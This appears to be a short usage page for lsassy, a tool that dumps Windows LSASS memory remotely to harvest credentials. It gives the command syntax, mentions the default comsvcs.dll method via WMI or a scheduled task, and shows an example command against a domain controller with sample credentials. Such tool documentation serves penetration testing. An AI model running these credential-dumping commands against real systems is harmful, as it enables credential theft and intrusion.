# Basic Usage

**lsassy** works out of the box using **impacket** synthax.

```bash
lsassy [--hashes [LM:]NT] [<domain>/]<user>[:<password>]@<target>
```

By default, lsassy will try to dump lsass remotely using `comsvcs.dll` method, either via WMI or via a remote scheduled task.

## Example

```
lsassy adsec.local/jsnow:Winter_is_coming@dc01.adsec.local
```